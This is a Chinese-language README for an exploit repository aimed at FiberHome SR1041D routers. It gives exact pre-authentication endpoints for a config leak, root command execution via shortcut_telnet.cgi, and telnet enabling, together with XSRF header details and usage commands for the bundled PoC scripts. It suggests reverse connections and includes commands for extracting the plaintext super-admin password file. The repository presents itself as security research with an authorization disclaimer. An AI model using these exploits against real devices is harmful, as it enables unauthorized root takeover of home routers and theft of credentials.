# FiberHome SR1041D 预认证漏洞研究

FiberHome SR1041D 路由器 Web 管理界面的预认证信息泄露、root 命令执行和 telnet 开启接口的 PoC 与使用说明。

## 设备信息

- 型号：FiberHome SR1041D
- 硬件/固件包标识：SR1041D_R1A
- 固件版本：RP0100（中国联通定制版）
- 联通版本号：RP0100
- 平台：MIPS32 big-endian，Linux 4.4.140，Luna SDK 4.0.0

本仓库仅在上面的版本验证。RP0102、RP0104 等其他版本未验证。不同批次的设备请自行核对版本。

本仓库不包含固件、厂商二进制、Web 资源或备份文件。

> 后台登录密码请查看设备背面标签。本仓库不包含任何设备密码、telnet key、MAC 地址、序列号、配置文件、会话数据或固件备份。

## 漏洞概述

### 1. 预认证信息泄露

```text
GET /cgi-bin/ajax?ajaxmethod=get_web_config&_=<random>&token=<urlencoded UA>
```

无需登录即可读取设备配置。返回内容可能包含敏感信息，请不要把命令输出提交到仓库或公开。

### 2. 预认证 root 命令执行

```text
GET /cgi-bin/shortcut_telnet.cgi?<urlencoded command>
```

无需认证，命令由 Web 服务以 root 权限执行，命令内容会写入 `/var/fiberweb_telnet.sh`。URL 查询串可用长度约 256 字节，长命令请拆分、编码或改用反向连接。

### 3. telnet 开启接口

```text
GET /telnet?enable=1&key=<device-specific-key>
```

key 是设备相关值，本仓库不提供。端口 23 已经开启时不需要此接口。

### 4. AJAX 调用与 XSRF

- GET：`X-XSRF-TOKEN = sha256(query)`，并附加 `token=<urlencoded User-Agent>`。
- POST：`X-XSRF-TOKEN = sha256(body)`。
- 请求头需要 `X-Requested-With: XMLHttpRequest`。
- 登录流程：先调用 `get_refresh_sessionid`，再用返回的 `sessionid` 调用 `do_login`，密码参数为 `loginpd = sha256(password)`。

## 目录

```text
.
├── fh.py                    # AJAX 调用库
├── poc/
│   ├── info_leak.py         # 预认证 get_web_config 信息泄露
│   ├── rce.py               # 预认证命令执行
│   ├── login.py             # Web 登录并保持会话
│   └── enable_telnet.py     # 调用 /telnet 开启接口
├── scripts/
│   └── target_shell.sh      # 交互式 telnet shell
├── docs/
│   └── endpoints.md         # 接口和参数说明
├── LICENSE
└── README.md
```

## 使用

所有示例使用 `<router-ip>` 占位，请替换成你自己的设备地址。默认示例为 `192.168.1.1`。

### 信息泄露

```bash
python3 poc/info_leak.py http://192.168.1.1
```

### 预认证命令执行

```bash
python3 poc/rce.py http://192.168.1.1 'uname -a'
```

如果命令没有返回输出，可以用它建立反向连接、写入文件，或执行较短的命令后再读取结果。查询串过长时命令会被截断。

### Web 登录

```bash
python3 poc/login.py http://192.168.1.1 --username admin
```

脚本会交互式询问密码，也可以使用环境变量：

```bash
ROUTER_PASS='<your-web-password>' python3 poc/login.py http://192.168.1.1 --username admin
```

Web 后台密码请查看设备背面标签。

### 开启 telnet

```bash
python3 poc/enable_telnet.py http://192.168.1.1 --key '<your-device-key>'
```

或者直接使用 shell 脚本：

```bash
TELNET_KEY='<your-device-key>' ./scripts/target_shell.sh 192.168.1.1
```

### 交互式 shell

```bash
./scripts/target_shell.sh 192.168.1.1
```

脚本会提示输入 root/telnet 密码；不会回显，也不会把密码写入仓库。按 `Ctrl-]` 退出。

如果端口 23 已关闭且没有提供 `TELNET_KEY`，脚本会退出；可以先通过 Web 界面、RCE 或其他方式开启 telnet，再重新执行。

### 获取超级管理员密码（研究）

在已获得 root shell 的授权设备上，Web 超级管理员凭据位于：

```text
/var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf
```

先在设备上把文件用 base64 输出：

```bash
cat /var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf | base64
```

把输出复制到本地，再解码并提取可打印字段：

```bash
echo '<粘贴 base64 输出>' | base64 -d | strings -a
```

输出中会出现 `WebSuperUsername`、`WebSuperPassword` 等字段，密码位于对应字段附近。也可以直接把文件用其他方式传出后再解析。

读取该文件需要 root 权限；预认证 `get_web_config` 只返回会话和基础信息，不包含该文件内容。

> 输出包含明文凭据。不要提交、截图或公开该输出；仅在本人拥有或明确授权的设备上操作。

## 免责声明

本项目仅用于本人拥有或已获得明确授权的设备、隔离实验网络和安全研究。请勿用于未经授权的设备或公网目标。使用本工具产生的一切后果由使用者自行承担。

## License

MIT License，详见 [LICENSE](LICENSE)。
